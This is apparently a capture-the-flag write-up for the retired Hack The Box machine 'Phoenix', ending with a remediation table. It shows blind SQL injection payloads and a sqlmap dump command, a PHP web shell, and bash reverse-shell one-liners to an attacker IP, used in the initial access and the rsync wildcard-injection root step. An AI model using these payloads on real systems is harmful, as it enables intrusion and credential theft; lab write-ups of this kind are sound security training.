# HackTheBox — Phoenix

**Platform:** Hack The Box
**Difficulty:** Hard
**OS:** Linux
**Target IP:** 10.10.11.149 *(HTB-assigned, changes per instance)*
**Hostname:** `phoenix.htb`
**Skills:** WordPress plugin enumeration, unauthenticated blind SQL injection (CVE-2021-24827), authenticated arbitrary file upload, password reuse, dual-NIC/2FA bypass pivoting, binary-encrypted shell script analysis (SHc), rsync wildcard injection

> This box is **retired** on HTB, so this writeup is safe to publish per HTB's content policy. Flag values and credentials have been redacted below — only the method is shown.

## Summary

Phoenix is a hard-rated Linux machine built around a WordPress security-company site. A vulnerable forum plugin exposes an unauthenticated blind SQL injection, which leaks WordPress user password hashes. Cracking those hashes yields valid credentials, which — combined with an authenticated file-upload vulnerability in another plugin — provide a web shell and a foothold as `wp-user`. Password reuse grants access to a second, higher-privileged Linux account, but only through a secondary network interface where two-factor authentication isn't enforced. Root is ultimately achieved by reverse-engineering a compiled/encrypted cron script and abusing a classic `rsync` wildcard injection to pop a privileged reverse shell.

## Enumeration

### Nmap

```
22/tcp  open  ssh
80/tcp  open  http
443/tcp open  https
```

The HTTPS certificate/response revealed the hostname **`phoenix.htb`**, added to `/etc/hosts`. The site was a blog/security-company page with sign-up, login, and forum sections, and its source confirmed it was built on **WordPress 5.9**.

### WPScan

```bash
wpscan --url https://phoenix.htb --enumerate u,at,ap --disable-tls-checks --api-token $WPSCANTOKEN
```

This enumerated several usernames (including the admin account `phoenix`, UID 1) and flagged three plugin vulnerabilities. The most significant was in the **Asgaros Forum** plugin, which had four known issues — two requiring admin access, one requiring subscriber-level access, and one that was **fully unauthenticated**: CVE-2021-24827.

## Initial Access

### CVE-2021-24827 — Asgaros Forum Unauthenticated SQL Injection

The vulnerability lives in the `subscribe_topic` parameter of the forum endpoint. A time-based blind payload confirmed injectability:

```bash
time curl -k 'https://phoenix.htb/forum/?subscribe_topic=1%20union%20select%201%20and%20sleep(10)' > /dev/null
time curl -k 'https://phoenix.htb/forum/?subscribe_topic=1%20union%20select%201%20and%20sleep(1)' > /dev/null
```

The response time scaled with the injected `sleep()` value, confirming a genuine time-based blind SQL injection.

### Automating Extraction with sqlmap

```bash
sqlmap --url "https://phoenix.htb/forum/?subscribe_topic=*" \
  --dbms=mysql --technique=T --level 5 \
  -D wordpress -T wp_users -C id,user_pass \
  --where "ID=1 or ID=5" --dump --batch
```

This dumped password hashes for the WordPress admin account (`phoenix`) and a second user (`john smith`). Both were cracked offline, recovering:

```
phoenix : [REDACTED]
john    : [REDACTED]
```

Attempting to log in via the WordPress login page with these credentials succeeded for authentication, but the site enforced **two-factor authentication**, blocking a direct admin-panel login.

### Authenticated File Upload → Web Shell

Reviewing the site's installed plugins, one (a "download from files"-style plugin) stood out. A public exploit for this plugin (found via Exploit-DB) allows an authenticated user to upload an arbitrary file, including a PHP web shell — bypassing the 2FA requirement since the vulnerable plugin endpoint doesn't gate on the second factor.

A minimal PHP payload was prepared:

```php
<?
echo("Lord")
system($_REQUEST['cmd']);
?>
```

TLS verification was disabled in the exploit script to work around the self-signed certificate, and it was run against the target:

```bash
python3 exploit.py https://phoenix.htb shell.phtml
```

The uploaded shell was confirmed functional:

```
https://phoenix.htb/wp-admin/shell.phtml?cmd=id
```

### Upgrading to a Reverse Shell

The request was sent to Burp Repeater, converted to a `POST`, and the `cmd` parameter was set to a bash reverse shell (URL-encoded):

```
cmd=bash -c 'bash -i >& /dev/tcp/<attacker-ip>/9001 0>&1'
```

With a listener running (`nc -nlvp 9001`), sending this request returned an interactive shell as **`wp-user`**.

## Lateral Movement — Shell as `editor`

A stable TTY was obtained:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

Attempting to `su` directly into the `editor` account (mapped in `/etc/passwd` to the real name "john smith") using the recovered `john` credentials failed. Checking network interfaces (`ip a`) revealed the host had a **second NIC** on a different internal subnet (`10.11.12.13`).

Attempting SSH to `editor` from the attacker machine (over the main interface) prompted for a second authentication factor — confirming the password itself was correct, but 2FA was enforced on that interface. Attempting SSH to the **same account over the internal/second interface**, however, succeeded without a 2FA prompt:

```bash
ssh editor@10.11.12.13
# password: [REDACTED]
```

This gave a shell as **`editor`**, and `user.txt` was retrieved.

## Privilege Escalation

Browsing the filesystem revealed a cron-related file in `/usr/local/bin` that could not be read as plaintext — it was packed/encrypted. Researching the `.sh.x` extension identified the tool **SHc**, which compiles/encrypts shell scripts using RC4 (ARC4) encryption to obscure their contents while still allowing them to execute.

### Recovering the Script Contents

Since the binary couldn't be decrypted directly, it was instead executed and suspended mid-run:

```bash
./cron.sh.x      # ran, appeared to hang
# Ctrl+Z to background/suspend it
jobs -p          # get the PID
cat /proc/<pid>/cmdline
```

Reading the live process's command line from `/proc/<pid>/cmdline` revealed the full decrypted script content in memory, including an `rsync` command used for backups.

### rsync Wildcard Injection

The script invoked `rsync` with a wildcard (e.g. `rsync * ...`) inside a directory where `editor` had write access (`/backups`). This is a well-known wildcard-injection pattern: since `rsync` supports a `-e` flag to specify a remote shell command, a specially-named file starting with `-e` can be picked up by the shell glob expansion and interpreted by `rsync` as a command-line **option** rather than a filename — effectively allowing arbitrary command execution as whatever user runs the cron job (root).

Two files were placed in the backup directory:

```bash
# the "payload" script rsync's -e will execute
echo -e '#!/bin/bash\n\nbash -i >& /dev/tcp/<attacker-ip>/1337 0>&1' > lord.sh

# a file whose name itself becomes the injected rsync argument
touch -- '-e bash lord.sh'
```

With a listener running (`nc -nlvp 1337`), waiting for the cron job's next scheduled run (every few minutes) caused `rsync` to glob-expand the directory contents, interpret the specially-named file as its `-e` option, and execute `bash lord.sh` — as **root**.

This returned a root shell, and `root.txt` was retrieved, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| CVE-2021-24827 (Asgaros Forum unauthenticated SQLi) | Outdated, vulnerable forum plugin accepting unsanitized input in `subscribe_topic` | Keep all WordPress plugins patched; use parameterized queries throughout plugin code |
| Weak password hashing / crackable hashes | WordPress's default hashing (phpass) is relatively fast and crackable for weak passwords | Enforce strong password policies; consider modern, slow hashing (bcrypt/Argon2) where the platform allows |
| Vulnerable file-upload plugin | A plugin allowed authenticated arbitrary file upload without restricting extensions/content | Patch/remove vulnerable plugins; restrict uploads to validated file types and store them outside web-executable paths |
| 2FA not enforced on all interfaces | SSH 2FA was only enforced on one network interface, leaving an internal interface as a bypass | Enforce authentication policies (including MFA) consistently across every interface and access path, not just the primary one |
| Password reuse | The same password was valid for both WordPress and the OS-level `editor` account | Enforce unique credentials across unrelated systems |
| Obfuscated (not encrypted) privileged script | SHc "encryption" only obscures the script from casual viewing — the plaintext is always present in the running process's memory | Don't rely on SHc or similar obfuscation as a security control; it provides no real confidentiality for script logic or embedded secrets |
| rsync wildcard injection | A cron job ran `rsync` with a shell-expanded wildcard inside a directory writable by a lower-privileged user | Avoid wildcards in privileged scripts operating on user-writable directories; use `--` to terminate option parsing, or explicit file lists instead of globs |

## Tools Used

- `nmap` — port/service scanning
- `wpscan` — WordPress enumeration and vulnerability identification
- `curl` — manual blind SQLi confirmation
- `sqlmap` — automated SQL injection exploitation and data extraction
- Exploit-DB PoC (file upload plugin) — web shell upload
- Burp Suite — request manipulation for the reverse shell trigger
- `netcat` — reverse shell listeners
- `ssh` / `su` — lateral movement
- `/proc/<pid>/cmdline` — recovering a running script's plaintext from memory
- `rsync` wildcard injection — privilege escalation to root
